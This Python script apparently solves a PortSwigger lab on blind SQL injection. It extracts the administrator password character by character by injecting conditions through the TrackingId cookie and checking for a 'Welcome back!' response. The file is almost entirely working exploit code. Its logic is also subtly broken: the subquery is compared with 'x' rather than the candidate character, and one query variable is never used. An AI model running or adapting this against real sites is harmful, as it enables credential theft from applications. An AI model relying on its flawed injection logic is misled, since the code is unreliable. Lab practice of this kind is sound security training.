#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Blind SQL injection with conditional responses.
Extracts the administrator password character by character via TrackingId cookie injection.
"""

import argparse
import re
import string
import requests
import urllib3

urllib3.disable_warnings()

CHARSET = string.ascii_lowercase + string.digits


def inject(lab_host: str, tracking_id: str, condition: str) -> bool:
    cookie = f"TrackingId={tracking_id}' AND ({condition})='x'--; session=x"
    resp = requests.get(f"https://{lab_host}/", headers={"Cookie": cookie}, verify=False)
    return "Welcome back!" in resp.text


def get_tracking_id(lab_host: str) -> str:
    resp = requests.get(f"https://{lab_host}/", verify=False)
    match = re.search(r'TrackingId=([^;]+)', resp.headers.get("Set-Cookie", ""))
    return match.group(1) if match else "x"


def extract_password(lab_host: str, tracking_id: str) -> str:
    password = ""
    for pos in range(1, 21):
        for char in CHARSET:
            cond = f"SELECT SUBSTRING(password,{pos},1) FROM users WHERE username='administrator'"
            if inject(lab_host, tracking_id, f"(SELECT '{char}' FROM users WHERE username='administrator' AND SUBSTRING(password,{pos},1)='{char}')"):
                password += char
                print(f"\r[*] Password so far: {password}", end="", flush=True)
                break
    print()
    return password


def main():
    parser = argparse.ArgumentParser(description="Blind SQLi conditional responses — extract admin password")
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    parser.add_argument("--tracking-id", help="TrackingId cookie value (auto-detected if omitted)")
    args = parser.parse_args()

    tid = args.tracking_id or get_tracking_id(args.lab_host)
    print(f"[*] Using TrackingId: {tid}")

    password = extract_password(args.lab_host, tid)
    print(f"[+] Administrator password: {password}")


if __name__ == "__main__":
    main()
